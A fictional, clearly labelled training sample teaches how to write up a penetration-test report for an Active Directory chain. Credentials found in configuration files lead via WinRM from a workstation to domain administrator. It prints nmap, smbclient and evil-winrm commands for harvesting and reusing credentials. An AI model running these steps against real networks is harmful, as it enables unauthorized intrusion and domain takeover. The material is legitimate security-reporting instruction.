---
title: "AD chain - report writing sample"
author: "Fictional reference material"
---

<div class="sample-banner">FICTIONAL TRAINING SAMPLE - invented hosts, credentials, findings and transcripts. No assessment was performed. Evidence filenames are illustrative slots, not supplied screenshots.</div>

# TRAINING domain - three-host AD chain

## Scope, starting position and result

This fictional chain begins with a **supplied standard domain credential** and ends with administrative access to all three assigned hosts. It illustrates how to document credential provenance and each transition without allowing evidence from one host to stand in for another.

| System | Address | Role | Final scenario access |
|---|---|---|---|
| WS01 | 192.0.2.101 | Build workstation | Local administrator |
| WS02 | 192.0.2.102 | Operations server | Local administrator |
| DC01 | 192.0.2.110 | Domain controller | Domain administrator |

Domain: `training.example.test`; NetBIOS name: `TRAINING`.
Supplied identity: `TRAINING\alex`; fictional password: `Fictional-Start-Only!`.
No privileged starting access is assumed. All credentials and transcripts in this sample are invented.

## Chain overview and prerequisites

| Transition | Credential source | Validation and resulting access |
|---|---|---|
| Supplied user to svc_build | Readable Build share on WS01 | WinRM on WS01; administrator group and elevated token checked |
| WS01 to svc_ops | Deployment configuration read after WS01 compromise | WinRM on WS02; local administrator verified independently |
| WS02 to adm_backup | Legacy backup configuration read after WS02 compromise | WinRM on DC01; Domain Admins membership and administrative proof |

This is a credential-exposure and privileged-reuse chain. It does not rely on poisoning, relay, password spraying or inferred graph edges. The configuration files, access checks and successful logons are separate pieces of evidence.

## 1. Establish host identities and share access

The three addresses were supplied in scope. Service discovery was restricted to the ports used by the proposed manual path:

```sh
nmap -Pn -sV -p445,5985 -oA evidence/ad-scoped-services \
  192.0.2.101 192.0.2.102 192.0.2.110
smbclient -L //192.0.2.101 -U 'TRAINING/alex%Fictional-Start-Only!'
smbclient //192.0.2.101/Build \
  -U 'TRAINING/alex%Fictional-Start-Only!' \
  -c 'get appsettings.ini evidence/ws01-build-appsettings.ini'
```

The supplied user could retrieve this specific file. The fictional file contained:

```ini
# FICTIONAL LAB VALUES
service_user=TRAINING\svc_build
service_password=Fictional-Build-Only!
```

**AD-E01** should show the supplied-user session and successful file retrieval. **AD-E02** should preserve the filename and credential fields. A share listing alone would not show that the file was readable, and a credential in a file would not demonstrate that it remained valid.

A negative control against the WS02 administrative share was also recorded using the supplied identity:

```sh
smbclient //192.0.2.102/C$ \
  -U 'TRAINING/alex%Fictional-Start-Only!' \
  -c 'get Ops/legacy-backup.ini evidence/alex-backup.ini'
```

Illustrative result: `tree connect failed: NT_STATUS_ACCESS_DENIED`. This establishes failure through that administrative-share path; it does not establish that every possible path to the file was inaccessible.

## 2. Validate svc_build and compromise WS01

```sh
evil-winrm -i 192.0.2.101 -u 'TRAINING\svc_build' \
  -p 'Fictional-Build-Only!'
```

Within the resulting interactive session:

```powershell
whoami
hostname
ipconfig
whoami /groups
type C:\Users\Administrator\Desktop\proof.txt
```

The fictional evidence shows `training\svc_build`, hostname `WS01`, address `192.0.2.101`, enabled membership in `BUILTIN\Administrators`, and a high-integrity token. The administrative proof reads `FICTIONAL-WS01-ADMIN-PROOF`. The scenario explicitly assumes that WinRM is enabled and remote token policy permits this account's administrative session.

**AD-E03** must include the WS01 identity, address and administrative proof. Membership in an AD group with an administrative-sounding name would not be equivalent to the demonstrated local access.


## 3. Recover the next credential on WS01

Only after establishing the WS01 administrative session was the deployment configuration examined:

```powershell
Get-Item C:\Build\deploy.ini | Select-Object FullName,Length,LastWriteTime
Get-Content C:\Build\deploy.ini
```

Illustrative relevant content:

```ini
# FICTIONAL LAB VALUES
remote_server=WS02
run_as=TRAINING\svc_ops
password=Fictional-Ops-Only!
```

**AD-E04** should preserve the exact path, the principal under which the file was read, and the relevant fields. This establishes credential provenance. It does not establish the account's privileges on WS02 until authentication and authorization are checked there.

## 4. Validate WS02 independently

```sh
evil-winrm -i 192.0.2.102 -u 'TRAINING\svc_ops' \
  -p 'Fictional-Ops-Only!'
```

Within that separate session:

```powershell
whoami
hostname
ipconfig
whoami /groups
type C:\Users\Administrator\Desktop\proof.txt
```

The fictional output identifies `training\svc_ops` on `WS02`, with address `192.0.2.102`, an enabled local-administrator group and high-integrity token. The proof is `FICTIONAL-WS02-ADMIN-PROOF`. **AD-E05** is a separate screenshot from WS01; a shared terminal title or a successful command exit is not sufficient host attribution.

A legacy backup configuration on WS02 then disclosed a third account:

```powershell
Get-Item C:\Ops\legacy-backup.ini | Select-Object FullName,Length,LastWriteTime
Get-Content C:\Ops\legacy-backup.ini
```

```ini
# FICTIONAL LAB VALUES
backup_account=TRAINING\adm_backup
backup_password=Fictional-Admin-Only!
```

The supplied identity was denied access through the administrative share in the earlier negative control. The successful read documented here uses the WS02 administrative session already established. **AD-E06** should capture both the path and the relevant content. The prefix `adm_` is a naming hint, not evidence of domain-administrator rights.


## 5. Validate DC01 access and domain privileges

```sh
evil-winrm -i 192.0.2.110 -u 'TRAINING\adm_backup' \
  -p 'Fictional-Admin-Only!'
```

Inside the resulting session:

```powershell
whoami
hostname
ipconfig
whoami /groups
type C:\Users\Administrator\Desktop\proof.txt
```

Illustrative relevant output:

```text
PS C:\> whoami
training\adm_backup
PS C:\> hostname
DC01
PS C:\> ipconfig
IPv4 Address . . . . . . . . . . . : 192.0.2.110
PS C:\> whoami /groups
TRAINING\Domain Admins     ...     Enabled group
Mandatory Label\High Mandatory Level  ...
PS C:\> type C:\Users\Administrator\Desktop\proof.txt
FICTIONAL-DC01-ADMIN-PROOF
```

**AD-E07** should preserve the complete group identifiers in a real capture, along with the original proof-file read and the target IP. The ellipses above are presentation abbreviations in an invented transcript; they are not instructions to edit real evidence screenshots.

The observed Domain Admins membership and successful access to the original administrative proof support the scenario's final privilege claim. The credential's name, a BloodHound path, or successful authentication alone would not justify that claim.

## 6. Findings, impact and boundaries

The chain depends on three discrete secret exposures and unnecessary privilege assignment/reuse:

1. The standard supplied user could read a build configuration containing an elevated service credential.
2. Administrative access to WS01 exposed an operations credential accepted as a local administrator on WS02.
3. Administrative access to WS02 exposed a domain-administrator credential accepted on DC01.

The result was obtained with individual, scoped authentications. No success is claimed for hosts outside the three named systems. No additional domain data was collected merely because the final account had broader privileges.

Remediation should remove plaintext secrets from shared/application configurations, rotate each exposed credential, reduce service-account rights, and separate workstation/server/domain administrative identities. Fixing only the last exposed credential leaves the first two compromise transitions intact.

## 7. Cleanup and evidence coverage

This example uses authentication and file reads. No account, group membership, ACL, service or scheduled task was changed. Interactive sessions were closed after evidence capture. Real reports should distinguish “no persistent changes observed” from an unsupported promise that the target is unchanged.

| ID | Host/context | What it establishes |
|---|---|---|
| AD-E01 | WS01 SMB, supplied alex identity | Specific file could be read by the starting account |
| AD-E02 | Retrieved build configuration | svc_build credential source |
| AD-E03 | WS01 interactive shell | Host attribution and administrative proof |
| AD-E04 | WS01 deployment file | svc_ops credential source after WS01 compromise |
| AD-E05 | WS02 interactive shell | Independent host attribution and proof |
| AD-E06 | WS02 backup configuration | adm_backup credential source |
| AD-E07 | DC01 interactive shell | Final privilege, target address and proof |

The report should also retain the exact scan output and complete command transcripts. Screenshot references complement those records; they do not replace the explanation of how each privilege transition was established.

